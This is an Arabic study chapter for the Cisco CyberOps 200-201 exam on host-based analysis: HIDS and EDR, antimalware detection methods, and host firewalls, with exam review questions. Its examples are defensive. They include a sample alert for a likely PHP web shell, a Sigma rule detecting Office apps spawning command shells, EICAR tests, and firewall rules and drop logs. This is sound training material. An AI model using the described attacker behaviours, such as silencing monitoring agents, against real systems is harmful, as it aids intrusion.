## الفصل 3 — التحليل على مستوى المضيف (Host-Based Analysis)

يمثل هذا المجال **20%** من امتحان 200-201 حسب الوزن المنشور في المخطط الرسمي، وهو المكان الذي ينتقل فيه محلل مركز العمليات الأمنية (SOC Analyst) من «ماذا رأت الشبكة؟» إلى «ماذا حدث فعلاً على الجهاز؟». الشبكة ترى الاتصالات، أما الـ Host فيرى العمليات والملفات والمفاتيح في السجل (Registry) وحسابات المستخدمين وأوامر الـ Shell. كثير من الهجمات الحديثة مشفرة على الشبكة بالكامل عبر TLS، فلا يبقى دليل واضح إلا على الجهاز الطرفي (Endpoint).

نبدأ في **3.1** بتقنيات حماية الأجهزة الطرفية وكيف تكتشف التهديد: القواعد (Rules) والتواقيع (Signatures) والذكاء الاصطناعي التنبؤي (Predictive AI)، وذلك في ثلاث تقنيات: كشف التسلل على الـ Host (HIDS) ومكافحة البرامج الضارة والـ Firewall المحلي. ثم في **3.2** نتعرف على مكونات نظامي Windows وLinux التي يقابلها المحلل في كل تحقيق. وفي **3.3** نتحدث عن الإسناد (Attribution): الأصول، والجهة المهاجمة، ومؤشرات الاختراق (IOC) ومؤشرات الهجوم (IOA)، وتسلسل العهدة. وفي **3.4** نميز أنواع الأدلة: الأفضل والمعززة وغير المباشرة. وفي **3.5** نقرأ سجلات أنظمة التشغيل والـ SIEM والـ SOAR والتطبيقات والـ CLI. وأخيراً في **3.6** (التي يرقم المخطط الرسمي بنودها 3.7.a–3.7.c) نفسر تقارير بيئات التفجير الآمن (Sandbox).

للأساسيات الأولى (صلاحيات الملفات، والـ Event Viewer، وأدوات netstat وtcpdump، وإزالة البرامج الضارة) راجع فصل [أمن الأجهزة الطرفية في كتاب CCST Cybersecurity](../ccst-cybersecurity-100-160/03-endpoint-security.md)، فهذا الفصل يبني عليه ويذهب أعمق إلى مستوى التحليل.

**تنبيه قانوني وأخلاقي:** كل مخرجات السجلات والأوامر في هذا الفصل تمثيلية (representative) أُعدت لأغراض التعليم بعناوين مختبرية (RFC 1918 وRFC 5737 و2001:db8::/32) ونطاقات example.com، ولم تُجمع من أنظمة إنتاج. أي محاكاة هجومية تُجرى فقط على أجهزة مختبر تملكها، وعينة الاختبار الوحيدة المقبولة لمكافحة الفيروسات هي ملف EICAR.

<a id="topic-3.1.a"></a>
### 3.1.a — كشف التسلل على المضيف (Host-based intrusion detection)

#### الشرح

هذا الموضوع تحت الهدف 3.1 «صِف وظيفة تقنيات الأجهزة الطرفية في المراقبة الأمنية باستخدام القواعد والتواقيع والذكاء الاصطناعي التنبؤي». **نظام كشف التسلل على الـ Host (HIDS — Host-based Intrusion Detection System)** برنامج Agent يعمل على الـ Server أو الحاسوب نفسه، ويراقب ما يحدث داخله: الملفات وسلامتها، والسجلات، والعمليات، ومفاتيح الـ Registry، وحسابات المستخدمين، والاتصالات الصادرة من كل عملية. بخلاف الـ NIDS الذي يرى الـ Packets على السلك، يرى الـ HIDS الأشياء **بعد فك التشفير** وبعد أن يصل الأمر إلى نظام التشغيل، فيعرف أي عملية فتحت أي ملف، ومن أي حساب.

**أساليب الكشف الثلاثة التي يذكرها المخطط:**

- **القواعد (Rules):** منطق يكتبه المحلل أو المورد، مثل «إذا ظهرت خمس محاولات دخول SSH فاشلة من العنوان نفسه خلال دقيقتين فأطلق تنبيهاً بمستوى 10». القواعد تصف **سلوكاً** أو **حالة** ولا تحتاج نموذجاً لملف بعينه. أمثلتها في الأنظمة مفتوحة المصدر قواعد OSSEC وWazuh المكتوبة بصيغة XML، وقواعد Sigma المحايدة التي تُترجم إلى لغة أي SIEM.
- **التواقيع (Signatures):** نمط معروف مسبقاً لهجوم أو ملف ضار، مثل سلسلة نصية في ملف Web shell، أو قيمة Hash لأداة معروفة، أو مسار مستخدم في Rootkit شهير. دقيقة جداً ضد المعروف، وعمياء ضد الجديد (Zero-day) أو المعدل قليلاً.
- **الذكاء الاصطناعي التنبؤي (Predictive AI) والتحليل السلوكي:** نماذج تعلم آلي (Machine Learning) تُدرَّب على ملايين العينات الطبيعية والضارة، فتعطي **درجة احتمال** (Score) بأن سلوكاً أو ملفاً ضار حتى لو لم يُرَ من قبل. وتشمل أيضاً كشف الشذوذ (Anomaly detection) بمقارنة السلوك الحالي بخط أساس (Baseline) للجهاز أو المستخدم. ميزتها اكتشاف الجديد، وعيبها **إيجابيات كاذبة** أكثر وصعوبة تفسير القرار.

**وظائف الـ HIDS الأساسية:**

| الوظيفة | ماذا تراقب | مثال على تنبيه |
|---|---|---|
| مراقبة سلامة الملفات (FIM — File Integrity Monitoring) | Hash وصلاحيات ومالك ملفات حساسة | تغير `/etc/passwd` أو `C:\Windows\System32\drivers\etc\hosts` |
| تحليل السجلات (Log analysis) | سجلات النظام والتطبيقات | محاولات تخمين كلمات مرور SSH أو RDP |
| كشف الـ Rootkit | ملفات وعمليات مخفية، تعديلات النواة | عملية تظهر في `/proc` ولا تظهر في `ps` |
| مراقبة الـ Registry | مفاتيح التشغيل التلقائي والخدمات | قيمة جديدة في `HKLM\...\Run` |
| تدقيق الـ Policies (Policy/SCA) | مقارنة الإعدادات بمعيار مثل CIS | تفعيل دخول root المباشر عبر SSH |
| الاستجابة النشطة (Active response) | تنفيذ إجراء تلقائي | حظر العنوان مؤقتاً في الـ Firewall المحلي |

عندما يضيف النظام **منع** الفعل وليس فقط كشفه يصبح **HIPS (Host-based Intrusion Prevention System)**. واليوم دُمجت هذه الوظائف في منصات **الكشف والاستجابة على الأجهزة الطرفية (EDR — Endpoint Detection and Response)** مثل Cisco Secure Endpoint، التي تسجل تسلسل العمليات كاملاً (من أنشأ من؟) وترسل البيانات إلى خلفية سحابية تحللها بالتواقيع والقواعد والتعلم الآلي معاً، ثم تتيح عزل الجهاز عن الشبكة بضغطة واحدة. وعند ضم بيانات الشبكة والبريد والهوية إلى بيانات الـ EDR يُسمى ذلك **XDR (Extended Detection and Response)**.

```mermaid
flowchart LR
    A["Agent على المضيف"] -->|"أحداث: ملفات، عمليات، Registry، سجلات"| M["محرك التحليل / Manager"]
    M --> R["القواعد"]
    M --> S["التواقيع"]
    M --> P["نموذج تنبؤي / Baseline"]
    R & S & P --> AL["تنبيه بمستوى خطورة"]
    AL --> SIEM["SIEM / SOAR"]
    AL --> AR["استجابة نشطة: حظر أو عزل"]
```

#### مثال عملي

قاعدة FIM مبسطة وتنبيه يمثل ما يرسله HIDS Agent مفتوح المصدر إلى الـ SIEM (مخرجات تمثيلية بصيغة JSON):

```json
{
  "timestamp": "2026-03-14T09:12:44.513+0000",
  "agent": {"name": "web01", "ip": "10.10.30.21"},
  "rule": {"id": "550", "level": 7, "description": "Integrity checksum changed."},
  "syscheck": {
    "path": "/var/www/html/upload/img.php",
    "event": "modified",
    "md5_before": "9e107d9d372bb6826bd81d3542a419d6",
    "md5_after":  "e4d909c290d0fb1ca068ffaddf22cbd0",
    "uname_after": "www-data",
    "perm_after": "rw-r--r--"
  }
}
```

القراءة التحليلية: ملف PHP داخل مجلد **رفع الصور** تغير محتواه، والمالك هو حساب خدمة الويب `www-data`. ملفات PHP لا يجب أن توجد أصلاً في مجلد الرفع، فهذا مؤشر قوي على **Web shell**. الخطوة التالية: مقارنة وقت التغيير بسجلات الوصول للـ Web server لمعرفة الـ Request الذي رفع الملف، ثم البحث عن عمليات أطلقها `www-data` بعد ذلك الوقت.

وقاعدة سلوكية بصيغة Sigma (مثال تعليمي) تبحث عن تسلسل عمليات مريب على Windows:

```yaml
title: Office application spawning a command shell
logsource: {product: windows, category: process_creation}
detection:
  selection:
    ParentImage|endswith: ['\WINWORD.EXE', '\EXCEL.EXE']
    Image|endswith: ['\cmd.exe', '\powershell.exe']
  condition: selection
level: high
```

هذه قاعدة لا تعرف أي ملف ضار بعينه؛ هي تصف **سلوكاً** شاذاً: برنامج Word لا يُنتظر منه أن يشغل PowerShell.

#### الأخطاء الشائعة

- **الخلط بين HIDS وNIDS:** الأول على الجهاز ويرى ما بعد فك التشفير، والثاني على الشبكة ولا يرى داخل TLS دون فك تشفير.
- **مراقبة كل الملفات في FIM** فيغرق الفريق بتنبيهات تغير ملفات السجلات والـ Cache؛ راقب الملفات الحساسة والثابتة فقط.
- **الاعتقاد أن التواقيع تكشف الجديد:** التوقيع يكشف ما رآه المورد من قبل فقط.
- **إهمال صحة الـ Agent:** Agent متوقف أو لا يرسل منذ أيام يعني جهازاً أعمى، والمهاجم كثيراً ما يحاول إيقافه أولاً.
- **تفعيل الاستجابة النشطة دون استثناءات** فيحظر النظام عنوان ماسح الثغرات الداخلي أو الـ Gateway نفسه.

#### استكشاف الأعطال

1. **لا تصل تنبيهات من جهاز:** تحقق من حالة خدمة الـ Agent، ومن اتصاله بالـ Manager (الـ Port المستخدم مفتوح في الـ Firewall؟)، ومن تطابق مفاتيح التسجيل، ومن الساعة (انحراف الوقت يفسد الترتيب).
2. **سيل من تنبيهات FIM:** راجع نطاق المراقبة واستثنِ المسارات المتغيرة بطبيعتها، وفعّل الإبلاغ عن التغيير الفعلي في المحتوى لا وقت التعديل فقط.
3. **قاعدة لا تُطلق رغم حدوث الفعل:** اختبر القاعدة على سطر سجل حقيقي بأداة اختبار القواعد في المنتج، وتحقق من أن مصدر السجل يُجمع أصلاً ومن صيغة الحقول.
4. **إيجابيات كاذبة من النموذج التنبؤي:** أضف استثناءً مضبوطاً (بالـ Hash أو بالتوقيع الرقمي للناشر) لا استثناءً لمجلد كامل.

#### نقاط مهمة للامتحان

- الـ HIDS يراقب الملفات والسجلات والعمليات والـ Registry على الجهاز نفسه؛ والـ HIPS يمنع أيضاً.
- التواقيع = معروف ودقيق؛ القواعد = منطق سلوكي يكتبه المحلل؛ الذكاء التنبؤي = درجة احتمال تكتشف الجديد مع إيجابيات كاذبة أكثر.
- مراقبة سلامة الملفات تعتمد على مقارنة الـ Hash بخط أساس.
- الـ EDR يجمع تسلسل العمليات ويتيح العزل والاستجابة؛ الـ XDR يضيف مصادر الشبكة والبريد والهوية.
- الـ HIDS يرى ما تخفيه الشبكة المشفرة، لكنه يستهلك موارد الجهاز ويحتاج Agent على كل جهاز.

#### أسئلة مراجعة

1. لماذا قد يكتشف الـ HIDS هجوماً على موقع HTTPS بينما يفشل الـ NIDS في اكتشافه؟
   <details><summary>الإجابة</summary>لأن الـ HIDS يعمل على الـ Server بعد فك تشفير TLS، فيرى الملفات التي كُتبت والعمليات التي شُغلت، بينما يرى الـ NIDS حركة مشفرة فقط.</details>
2. تنبيه يقول «تغير Hash الملف `/etc/sudoers`». ما تقنية الكشف المستخدمة؟
   <details><summary>الإجابة</summary>مراقبة سلامة الملفات (FIM)، التي تقارن Hash الملف الحالي بالـ Hash المحفوظ في خط الأساس.</details>
3. ما الفرق الجوهري بين قاعدة سلوكية وتوقيع؟
   <details><summary>الإجابة</summary>التوقيع يطابق نمطاً محدداً معروفاً (سلسلة أو Hash)، والقاعدة تصف سلوكاً أو شرطاً منطقياً (مثل عدد محاولات أو علاقة أب-ابن بين عمليات) بغض النظر عن الملف.</details>
4. ما ميزة النموذج التنبؤي وما عيبه الأساسي؟
   <details><summary>الإجابة</summary>ميزته اكتشاف التهديدات الجديدة غير المعروفة بإعطاء درجة احتمال، وعيبه زيادة الإيجابيات الكاذبة وصعوبة تفسير سبب القرار.</details>
5. HIDS Agent على Server لم يرسل أي حدث منذ ثلاثة أيام. لماذا يجب التعامل مع ذلك كحدث أمني محتمل؟
   <details><summary>الإجابة</summary>لأن المهاجمين يوقفون أدوات المراقبة غالباً كخطوة تهرب دفاعي؛ وحتى لو كان السبب عطلاً فالجهاز صار بلا رقابة ويجب إصلاحه والتحقق من سبب التوقف.</details>

#### اللابات وبنك الأسئلة

- [وحدة CCNA Cybersecurity 03: التحليل على مستوى الـ Host](../../../security/ccna-cybersecurity/03-host-based-analysis/README.md).
- الأساسيات: [3.1 مفاهيم أمن أنظمة التشغيل في كتاب CCST](../ccst-cybersecurity-100-160/03-endpoint-security.md#topic-3.1).
- [Lab: Endpoint protection technologies: HIDS (file integrity and log rules), antimalware (signatures, YARA, predictive scoring) and host firewalls](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-01-endpoint-protection-technologies/README.md) — المستوى الأساسي.
- [Lab: Troubleshooting endpoint protection: host firewall rule order and policy, AV signature and exclusion faults, YARA rule tuning and FIM scope](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-06-hids-av-hostfw-tuning/README.md) — المستوى المتوسط.
- [Lab: Endpoint defense in depth: purple-team replay against firewall, ASR, antimalware, application control, HIDS and log forwarding](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-11-endpoint-defense-in-depth/README.md) — المستوى المتقدم.
- بنك الأسئلة: [22 سؤالاً تدريبياً أصلياً لهذا الموضوع](../../../questions/ccnacbr-200-201-v1.2/3.1.a.yaml)، وتظهر أيضاً في [محاكي الامتحانات](../../../exam/index.html).

<a id="topic-3.1.b"></a>
### 3.1.b — مكافحة البرامج الضارة والفيروسات (Antimalware and antivirus)

#### الشرح

**مكافحة الفيروسات (Antivirus)** في الأصل برنامج يبحث في الملفات عن تواقيع فيروسات معروفة. ومع تنوع التهديدات (ديدان، وأحصنة طروادة، وبرامج فدية Ransomware، وبرامج تجسس Spyware، وأدوات تحكم عن بعد RAT) صار المصطلح الأشمل **مكافحة البرامج الضارة (Antimalware)**. وفي الاستخدام اليومي يتداخل الاسمان، والمهم في الامتحان فهم **أساليب الكشف** وأين تعمل.

**أساليب الكشف:**

1. **الكشف بالتوقيع (Signature-based):** مقارنة الملف بقاعدة بيانات تحوي Hashes كاملة أو أجزاء مميزة من البايتات. سريع ودقيق، ويحتاج **تحديثاً مستمراً** لقاعدة التواقيع، ويفشل أمام الملفات المعدلة (Polymorphic) التي تغير شكلها مع كل نسخة.
2. **الكشف الإرشادي (Heuristic):** فحص بنية الملف وتعليماته بحثاً عن خصائص مريبة: تشفير ذاتي (Packing)، أو استدعاءات APIs لحقن الكود، أو أقسام بأسماء غريبة. يكتشف عائلات معدلة، لكنه يخطئ أحياناً.
3. **الكشف السلوكي (Behavioral):** مراقبة ما يفعله البرنامج أثناء التشغيل: هل يشفر مئات الملفات في دقيقة؟ هل يحذف النسخ الظلية (Shadow copies)؟ هل يحقن نفسه في عملية أخرى؟
4. **التعلم الآلي والذكاء التنبؤي:** نموذج يحسب من خصائص الملف الثابتة (PE Headers، والمكتبات المستوردة، والإنتروبيا) ومن سلوكه احتمال كونه ضاراً، ويحكم عليه **قبل التنفيذ** أحياناً.
5. **السمعة السحابية (Cloud reputation) وتحليل الـ Sandbox:** يرسل الـ Agent Hash الملف إلى السحابة؛ إن كان معروفاً جاء الحكم فوراً، وإن كان مجهولاً قد يُرسل الملف نفسه إلى بيئة تفجير آمن (انظر 3.7.a–c).

**أين يعمل الفحص؟** الفحص عند الوصول (On-access/Real-time) يعترض فتح الملف أو تنفيذه؛ والفحص المجدول (On-demand/Scheduled) يمسح القرص كاملاً؛ وهناك فحص الذاكرة والبريد وصفحات الويب. وفي Cisco يوجد **Cisco Secure Endpoint** (المعروف سابقاً بـ AMP for Endpoints) الذي يجمع السمعة السحابية مع **التحليل الرجعي (Retrospective security)**: إذا تبين لاحقاً أن ملفاً سُمح به كان ضاراً، يبلغك النظام بكل الأجهزة التي وصل إليها (Trajectory). وفي Windows يوجد **Microsoft Defender Antivirus** مدمجاً، ومعه ميزات مثل **قواعد تقليل سطح الهجوم (ASR)** التي تمنع سلوكيات (مثل تشغيل Office لعمليات فرعية).

| الأسلوب | يكتشف المعروف | يكتشف الجديد | معدل الإيجابيات الكاذبة | يحتاج تحديثاً |
|---|---|---|---|---|
| التوقيع | ممتاز | ضعيف | منخفض جداً | دائماً |
| الإرشادي | جيد | متوسط | متوسط | أحياناً |
| السلوكي | جيد | جيد | متوسط | قليلاً |
| التعلم الآلي | جيد | جيد | متوسط إلى مرتفع | تحديث النموذج |
| السمعة السحابية | ممتاز | حسب الـ Sandbox | منخفض | لحظي عبر السحابة |

**الإجراءات عند الكشف:** الحجر (Quarantine) بنقل الملف إلى منطقة معزولة مشفرة، أو الحذف، أو التنظيف (إزالة الكود الضار من ملف مصاب)، أو المنع فقط. والحجر هو الخيار الافتراضي الأفضل غالباً لأنه يحفظ العينة للتحليل ويسمح بالاستعادة عند الخطأ.

#### مثال عملي

اختبار سلامة سلسلة الكشف باستخدام **ملف EICAR** (ملف نصي معياري غير ضار تتعرف عليه منتجات مكافحة الفيروسات اتفاقاً لأغراض الاختبار) على جهاز Windows مختبري، ثم قراءة الحدث:

```powershell
PS> Get-MpComputerStatus | Select AMServiceEnabled,RealTimeProtectionEnabled,AntivirusSignatureLastUpdated
AMServiceEnabled RealTimeProtectionEnabled AntivirusSignatureLastUpdated
---------------- ------------------------- -----------------------------
            True                      True 3/14/2026 6:02:11 AM

PS> Get-MpThreatDetection | Select -First 1 InitialDetectionTime,ThreatID,ActionSuccess,Resources
InitialDetectionTime : 3/14/2026 9:30:05 AM
ThreatID             : 2147519003
ActionSuccess        : True
Resources            : {file:_C:\Users\analyst\Downloads\eicar.com.txt}
```

ويظهر في سجل الأحداث `Microsoft-Windows-Windows Defender/Operational` حدث بالمعرف **1116** (اكتُشف تهديد) ثم **1117** (اتُّخذ إجراء). مخرجات تمثيلية؛ تفاصيل الحقول تختلف حسب الإصدار. على Linux، تعطي أداة ClamAV مفتوحة المصدر مخرجات مثل:

```text
$ clamscan -r /home/analyst/samples
/home/analyst/samples/eicar.txt: Eicar-Signature FOUND
----------- SCAN SUMMARY -----------
Scanned files: 14
Infected files: 1
```

#### الأخطاء الشائعة

- **الظن أن تحديث المحرك يكفي** بينما قاعدة التواقيع قديمة منذ أسابيع.
- **استثناء مجلدات كاملة** (مثل `C:\Temp`) لحل مشكلة أداء، فيصبح المجلد ملاذاً للمهاجم.
- **حذف العينة فوراً** بدل حجرها، فيضيع الدليل وقيمة الـ Hash للبحث في بقية الأجهزة.
- **الاعتماد على مكافحة الفيروسات وحدها** أمام هجمات «العيش على موارد النظام» (Living off the land) التي تستخدم PowerShell وأدوات Windows الشرعية دون ملف ضار.
- **تشغيل منتجين للفحص الفوري معاً** فيتعارضان ويُبطئان الجهاز أو يعطل أحدهما الآخر.

#### استكشاف الأعطال

1. **تنبيه EICAR لا يظهر:** تحقق من تفعيل الحماية الفورية، ومن أن المسار غير مستثنى، ومن أن الـ Agent يرسل أحداثه إلى وحدة الإدارة.
2. **التواقيع لا تتحدث:** راجع اتصال الـ Agent بمصدر التحديث (الـ Proxy، والـ DNS، والشهادات)، وتاريخ آخر تحديث.
3. **برنامج شرعي يُحجر:** تحقق من الـ Hash والتوقيع الرقمي، وأرسله للمورد كإيجابية كاذبة، واستثنه بالـ Hash أو بالناشر.
4. **إصابة متكررة بعد التنظيف:** المصدر لم يُزل؛ ابحث عن آلية بقاء (Persistence) مثل مهمة مجدولة أو مفتاح Run، أو عن جهاز آخر في الشبكة يعيد النشر.

#### نقاط مهمة للامتحان

- التوقيع لا يكتشف إلا المعروف ويحتاج تحديثاً؛ الإرشادي والسلوكي والتعلم الآلي تكتشف الجديد مع إيجابيات كاذبة أكثر.
- الحجر يحفظ العينة؛ وهو أفضل من الحذف للتحليل والاستعادة.
- Cisco Secure Endpoint يقدم السمعة السحابية والتحليل الرجعي وتتبع مسار الملف بين الأجهزة.
- ملف EICAR هو الطريقة الآمنة لاختبار سلسلة الكشف والتنبيه.
- البرامج متعددة الأشكال (Polymorphic) والمحزومة (Packed) تتهرب من التواقيع.

#### أسئلة مراجعة

1. برنامج فدية جديد كلياً لم يُرَ من قبل يبدأ بتشفير الملفات. أي أسلوب كشف أرجح أن يوقفه؟
   <details><summary>الإجابة</summary>الكشف السلوكي (أو التعلم الآلي)، لأنه يلاحظ نمط التشفير الجماعي وحذف النسخ الظلية، بينما لا يوجد توقيع للعينة الجديدة.</details>
2. ما فائدة التحليل الرجعي في Cisco Secure Endpoint؟
   <details><summary>الإجابة</summary>إذا تغير الحكم على ملف من «غير معروف/نظيف» إلى «ضار» بعد السماح به، يُبلغ المحلل بالأجهزة التي وصل إليها الملف فيستطيع احتواءها.</details>
3. لماذا يُفضل الحجر على الحذف؟
   <details><summary>الإجابة</summary>لأنه يعطل الملف ويحفظه للتحليل والحصول على الـ Hash والبحث عنه، ويسمح بالاستعادة إن كانت إيجابية كاذبة.</details>
4. ما الغرض من ملف EICAR؟
   <details><summary>الإجابة</summary>اختبار أن منتج مكافحة الفيروسات يكتشف ويسجل وينبه بشكل صحيح دون استخدام برنامج ضار حقيقي.</details>
5. لماذا يفشل التوقيع أمام برنامج ضار متعدد الأشكال؟
   <details><summary>الإجابة</summary>لأن البرنامج يغير شكله (ومن ثم الـ Hash والبايتات) في كل نسخة، فلا تتطابق التواقيع الثابتة.</details>

#### اللابات وبنك الأسئلة

- [وحدة CCNA Cybersecurity 03: التحليل على مستوى الـ Host](../../../security/ccna-cybersecurity/03-host-based-analysis/README.md).
- الأساسيات: [3.6 إزالة البرامج الضارة في كتاب CCST](../ccst-cybersecurity-100-160/03-endpoint-security.md#topic-3.6).
- [Lab: Endpoint protection technologies: HIDS (file integrity and log rules), antimalware (signatures, YARA, predictive scoring) and host firewalls](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-01-endpoint-protection-technologies/README.md) — المستوى الأساسي.
- [Lab: Troubleshooting endpoint protection: host firewall rule order and policy, AV signature and exclusion faults, YARA rule tuning and FIM scope](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-06-hids-av-hostfw-tuning/README.md) — المستوى المتوسط.
- [Lab: Malware report triage and IOC pivoting: two sandbox reports, an evasive 'clean' verdict, hash and URL sweeps and a family YARA rule](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-09-malware-report-ioc-pivot/README.md) — المستوى المتوسط.
- [Lab: Endpoint defense in depth: purple-team replay against firewall, ASR, antimalware, application control, HIDS and log forwarding](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-11-endpoint-defense-in-depth/README.md) — المستوى المتقدم.
- بنك الأسئلة: [22 سؤالاً تدريبياً أصلياً لهذا الموضوع](../../../questions/ccnacbr-200-201-v1.2/3.1.b.yaml)، وتظهر أيضاً في [محاكي الامتحانات](../../../exam/index.html).

<a id="topic-3.1.c"></a>
### 3.1.c — الـ Firewall على مستوى المضيف (Host-based firewall)

#### الشرح

**الـ Firewall المحلي (Host-based firewall)** برنامج يعمل على الجهاز نفسه ويرشح الحركة الداخلة إليه والخارجة منه. هو آخر خط دفاع عند الجهاز، ويحميه حتى من أجهزة في **الـ VLAN نفسها** لا يمر اتصالها بالـ Firewall الشبكي أصلاً. ولهذا يُعد ركناً في مبدأ **الدفاع في العمق (Defense in depth)** وفي التقسيم الدقيق (Micro-segmentation): لو اختُرق حاسوب موظف، فإن Firewall المحلي على الحواسيب الأخرى يمنعه من الوصول إلى SMB Ports أو RDP عليها، فيبطئ **الحركة الجانبية (Lateral movement)**.

**ميزات لا يملكها الـ Firewall الشبكي:**

- **الوعي بالعملية (Application/process awareness):** يستطيع الـ Firewall المحلي أن يسمح لـ `chrome.exe` بالاتصال الصادر على الـ Port 443 ويمنع `powershell.exe` من الشيء نفسه، لأنه يعرف أي برنامج فتح الـ Socket.
- **الوعي بالموقع (Network location/profile):** في Windows ثلاثة ملفات تعريف: **Domain** و**Private** و**Public**؛ القواعد على شبكة المقهى (Public) أشد من شبكة المؤسسة.
- **السجل المحلي:** يسجل الاتصالات المرفوضة والمسموحة بأسماء البرامج، وهو دليل قيم في التحقيق.

**الأدوات الشائعة:**

| النظام | الأداة | ملاحظات |
|---|---|---|
| Windows | Windows Defender Firewall with Advanced Security | يُدار بالـ GUI أو `netsh advfirewall` أو PowerShell `NetSecurity` أو Group Policy |
| Linux | netfilter عبر `nftables` (الحديث) أو `iptables` (القديم) | أدوات أبسط: `ufw` في Ubuntu، و`firewalld` في RHEL |
| macOS | Application Firewall و`pf` | الأول على مستوى التطبيقات، والثاني مرشح Packets |

**كيف يرتبط بالقواعد والتواقيع والذكاء التنبؤي؟** الـ Firewall المحلي يعمل أساساً **بالقواعد** (Stateful: يسمح بالرد على اتصال بدأه الجهاز)، لكن في منصات الحماية الحديثة يتكامل مع **السمعة** (منع الاتصال بعناوين ونطاقات معروفة بالضرر — وهو نوع من التواقيع) ومع **التحليل التنبؤي** (عزل الجهاز تلقائياً عند درجة خطورة عالية من الـ EDR، إذ يُنفذ العزل عملياً بقواعد Firewall محلية تمنع كل شيء إلا الاتصال بوحدة الإدارة).

**ترتيب القواعد:** في iptables تُقيَّم القواعد **بالترتيب** وأول تطابق يفوز، ثم الـ Policy الافتراضية للسلسلة. أما في Windows Firewall فالترتيب ليس بالتسلسل، بل بالأولوية: قاعدة المنع الصريحة تغلب قاعدة السماح عموماً (مع استثناءات للقواعد المُصادَق عليها)، ثم السلوك الافتراضي للملف (الافتراضي: منع الداخل غير المطلوب، والسماح بالخارج).

```mermaid
flowchart TD
    P["Packet داخل"] --> S{"جزء من اتصال قائم؟"}
    S -- نعم --> OK["سماح (Stateful)"]
    S -- لا --> R{"قاعدة تطابق؟ (بالترتيب)"}
    R -- "سماح" --> OK
    R -- "منع" --> D["رفض + تسجيل"]
    R -- "لا تطابق" --> DEF["السياسة الافتراضية للملف/السلسلة"]
```

#### مثال عملي

**على Linux (nftables):** Policy تسمح بـ SSH من شبكة الإدارة فقط وتسجل الباقي.

```bash
sudo nft add table inet host
sudo nft add chain inet host input '{ type filter hook input priority 0; policy drop; }'
sudo nft add rule inet host input ct state established,related accept
sudo nft add rule inet host input iif lo accept
sudo nft add rule inet host input ip saddr 10.10.99.0/24 tcp dport 22 accept
sudo nft add rule inet host input log prefix '"HOSTFW-DROP "' counter drop
```

سطر يظهر في سجل النواة عند رفض محاولة (مخرجات تمثيلية):

```text
Mar 14 10:02:31 web01 kernel: HOSTFW-DROP IN=ens160 OUT= SRC=10.10.20.15 DST=10.10.30.21 LEN=60 TTL=63 PROTO=TCP SPT=51544 DPT=22 SYN
```

القراءة: جهاز المستخدم `10.10.20.15` (ليس من شبكة الإدارة) حاول فتح SSH على الـ Server، والعلامة `SYN` تعني بداية اتصال جديد، فرُفض. تكرار ذلك على عدة Servers يشير إلى استطلاع داخلي من جهاز قد يكون مخترقاً.

**على Windows:** تفعيل تسجيل الرفض وقراءة السجل:

```powershell
Set-NetFirewallProfile -Profile Domain,Private,Public -LogBlocked True -LogFileName '%systemroot%\system32\LogFiles\Firewall\pfirewall.log'
Get-Content C:\Windows\System32\LogFiles\Firewall\pfirewall.log -Tail 2
```

```text
2026-03-14 10:05:12 DROP TCP 10.10.20.15 10.10.30.40 51702 445 52 S 1203993211 0 64240 - - - RECEIVE
2026-03-14 10:05:12 DROP TCP 10.10.20.15 10.10.30.40 51703 3389 52 S 3311022890 0 64240 - - - RECEIVE
```

وفي سجل الأمان يظهر الحدث **5157** (منصة الترشيح منعت اتصالاً) إذا فُعل تدقيق منصة الترشيح (Filtering Platform Connection)، ويحمل اسم البرنامج ومعرف العملية.

#### الأخطاء الشائعة

- **إيقاف الـ Firewall المحلي** لأن «الشبكة محمية بـ Firewall مركزي»؛ فتنتشر الحركة الجانبية داخل الـ VLAN بحرية.
- **وضع قاعدة منع عامة قبل قاعدة السماح** في iptables، فلا تُقيم قاعدة السماح أبداً.
- **نسيان قاعدة `established,related`** فتنقطع الردود على اتصالات الجهاز نفسه.
- **قفل نفسك خارج الـ Server** بتطبيق Policy Drop عن بعد قبل السماح بـ SSH.
- **عدم تفعيل التسجيل**، فلا يبقى دليل على محاولات الاتصال المرفوضة.

#### استكشاف الأعطال

1. **تطبيق لا يتصل:** اعرض القواعد المطبقة فعلاً (`nft list ruleset` أو `Get-NetFirewallRule -Enabled True`) وحدد الملف النشط في Windows (`Get-NetConnectionProfile`).
2. **قاعدة السماح لا تعمل في iptables:** اعرض القواعد مع أرقام الأسطر والعدادات (`iptables -L -n -v --line-numbers`) لترى أي قاعدة تطابق أولاً.
3. **إعداد محلي يعود بعد تغييره:** غالباً مفروض من Group Policy أو من منصة إدارة الحماية؛ عدّل المصدر لا الجهاز.
4. **العزل التلقائي من الـ EDR لا يُرفع:** تحقق من اتصال الـ Agent بوحدة الإدارة، لأن أمر فك العزل يأتي منها.

#### نقاط مهمة للامتحان

- الـ Firewall المحلي يحمي من الأجهزة في الـ Subnet نفسها ويحد الحركة الجانبية.
- يملك وعياً بالبرنامج والملف الشبكي (Domain/Private/Public في Windows) لا يملكه الـ Firewall الشبكي.
- أدوات Linux: netfilter عبر nftables/iptables، وواجهاتها ufw وfirewalld.
- في iptables أول قاعدة مطابقة تفوز، ثم الـ Policy الافتراضية.
- عزل الجهاز في منصات EDR يُطبق عملياً بقواعد Firewall محلية.

#### أسئلة مراجعة

1. حاسوبان في الـ VLAN نفسها، أحدهما مخترق. أي Firewall يستطيع منعه من الوصول إلى SMB على الآخر؟
   <details><summary>الإجابة</summary>الـ Firewall المحلي على الحاسوب الهدف، لأن الحركة بينهما لا تمر عادة بالـ Firewall الشبكي.</details>
2. ما الميزة التي تسمح بمنع PowerShell من الاتصال بالإنترنت مع السماح للمتصفح؟
   <details><summary>الإجابة</summary>الوعي بالبرنامج (قواعد مبنية على مسار البرنامج) في الـ Firewall المحلي.</details>
3. في سجل `pfirewall.log` ظهرت عشرات محاولات DROP من عنوان داخلي واحد إلى الـ Port 445 والـ Port 3389 على عدة أجهزة. ما التفسير الأرجح؟
   <details><summary>الإجابة</summary>استطلاع أو محاولة حركة جانبية من جهاز داخلي قد يكون مخترقاً، ويجب التحقيق فيه.</details>
